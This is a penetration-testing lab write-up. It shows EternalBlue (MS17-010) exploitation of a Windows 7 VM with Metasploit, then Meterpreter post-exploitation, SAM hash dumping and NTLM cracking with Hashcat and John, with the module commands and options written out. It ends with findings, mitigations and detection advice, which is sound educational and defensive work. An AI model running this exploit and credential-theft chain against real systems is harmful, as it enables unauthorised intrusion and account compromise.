# Lab 05: Windows 7 Exploitation with EternalBlue (MS17-010)

**Category:** Exploitation / Post-exploitation · **Difficulty:** Intermediate · **Date:** April 2025

## 1. Objective
Exploit the EternalBlue (MS17-010) SMBv1 vulnerability on an unpatched Windows 7 VM, obtain a Meterpreter session, extract password hashes from the SAM database, and attempt to crack them.

## 2. Environment
- Attacker: Kali Linux [2024.2], Metasploit Framework
- Target: Windows 7 (unpatched), SMBv1 enabled, IP `192.168.239.197`
- Network: isolated NAT VirtualBox network
- Tools: arp-scan, Nmap (`smb-vuln-ms17-010` NSE script), Metasploit (`auxiliary/scanner/smb/smb_ms17_010`, `exploit/windows/smb/ms17_010_eternalblue`), Meterpreter, Hashcat, John the Ripper

## 3. Background
**MS17-010 (EternalBlue)** is a critical remote code execution vulnerability in Microsoft's SMBv1 protocol, patched in March 2017. It was used in WannaCry and NotPetya. Because SMBv1 is still enabled by default on older, unpatched Windows systems, it remains one of the most reliable footholds in a lab setting for learning the full exploit chain: discovery → confirmation → exploitation → post-exploitation → credential extraction → cracking.

## 4. Methodology

### 4.1 Discovery and confirmation
```bash
sudo arp-scan -l -v                               
nmap -sV -O -p 445 192.168.29.170                      
nmap --script smb-vuln-ms17-010 -p 445 192.168.29.170  
```
Nmap's vulnerability script confirmed the target was VULNERABLE to CVE-2017-0143 (MS17-010).

![ARP scan](screenshots/01-arp-scan-host-discovery.jpeg)
![Nmap SMB port](screenshots/02-nmap-smb-port-445.jpeg)
![Nmap default scripts](screenshots/03-nmap-default-scripts.jpeg)
![Nmap MS17-010 confirmation](screenshots/04-nmap-smb-vuln-ms17-010.jpeg)

Cross-checked the finding with Metasploit's own scanner module before attempting exploitation:
```
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 192.168.239.197
run
```
![Auxiliary module](screenshots/05-msf-auxiliary-scanner-module.jpeg)
![Auxiliary options](screenshots/06-msf-auxiliary-options.jpeg)
![Auxiliary result](screenshots/07-msf-auxiliary-run-result.jpeg)

### 4.2 Exploitation
```
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.239.197
show options
exploit
```
![Set RHOSTS](screenshots/08-msf-exploit-set-rhosts.jpeg)
![Exploit options](screenshots/09-msf-exploit-options.jpeg)

The exploit succeeded and opened a Meterpreter session with SYSTEM-level access.

![Meterpreter session opened](screenshots/10-meterpreter-session-opened.jpeg)
![Meterpreter sysinfo](screenshots/11-meterpreter-sysinfo.jpeg)

### 4.3 Post-exploitation
From the Meterpreter session: captured a screenshot of the victim's desktop (`screenshot`), browsed the filesystem (`dir`, `cd`), and dumped the SAM database (`hashdump`).

![Victim screenshot](screenshots/19-meterpreter-victim-screenshot.jpeg)
![hashdump output](screenshots/12-hashdump-output.jpeg)

`hashdump` returns each local account as `Username:RID:LM hash:NTLM hash:::`. The LM hash is the constant empty-password value (`aad3b435b51404eeaad3b435b51404ee`), meaning LM hashing is disabled and only the NTLM hash is usable.

### 4.4 Cracking the NTLM hashes
```bash
# save hashdump output to a file, then isolate just the NTLM hash column
hashcat -m 1000 -a 0 hashes.txt /usr/share/wordlists/Win7-NTML.lst
john --format=NT hashes.txt --wordlist=/usr/share/wordlists/Win7-NTML.lst
john --format=NT hashes.txt    
```
![Saved hashdump](screenshots/13-hashdump-saved-to-file.jpeg)
![Isolated NTLM hashes](screenshots/14-ntlm-hashes-isolated.jpeg)
![Hashcat run](screenshots/15-hashcat-dictionary-attack.jpeg)
![Hashcat cracked](screenshots/16-hashcat-cracked-result.jpeg)
![John dictionary attack](screenshots/17-john-the-ripper-dictionary.jpeg)
![John brute-force attack](screenshots/18-john-the-ripper-bruteforce.jpeg)

Hashcat recovered 3 of 3 unique password hashes from the target wordlist in under a second, including a 4-digit numeric password and a lowercase dictionary word. One account's hash corresponded to an empty/blank password.

## 5. Findings

| Finding | Risk | Evidence |
|---|---|---|
| SMBv1 enabled, vulnerable to MS17-010 (CVE-2017-0143) | Critical | Screenshots 04, 07 |
| Remote code execution achieved as SYSTEM via EternalBlue | Critical | Screenshot 10 |
| Local accounts protected only by weak passwords (4-digit PIN, dictionary word, one blank) | High | Screenshot 16 |
| LM hashing disabled (good) but NTLM hashes still crackable due to weak passwords | Medium | Screenshot 12 |

## 6. Mitigation / Detection
- Patch MS17-010 (apply MS17-010 security update) and disable SMBv1 entirely (`Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol`) unless something legacy requires it.
- Enforce a strong password policy; a 4-digit PIN and a dictionary word were both cracked in under a second.
- Segment legacy/unpatched systems away from general network access.
- **Detection:** EternalBlue has well-known IDS/IPS signatures (unusual SMB trans2 requests); endpoint detection should flag Meterpreter's in-memory behaviour and `hashdump`-style LSASS/SAM access.

## 7. Challenges & What I Learned
- Confirming the vulnerability two ways (Nmap script, then Metasploit's own scanner) before exploiting is good practice — it avoids wasting time on a false positive.
- The victim's IP changed between sessions (DHCP lease), so I always re-confirmed the current IP with `arp-scan`/Nmap before setting `RHOSTS` rather than assuming it stayed the same.
- Weak passwords made the hash-cracking step almost instant; a stronger password policy would have stopped this attack chain even after the exploit succeeded.
- This whole chain took 30 minutes.

## 8. References
- MS17-010 advisory: https://learn.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010
- CVE-2017-0143: https://nvd.nist.gov/vuln/detail/CVE-2017-0143
- Metasploit module: https://www.rapid7.com/db/modules/exploit/windows/smb/ms17_010_eternalblue/

---
*Performed in an isolated lab against a VM I own, for educational purposes only.*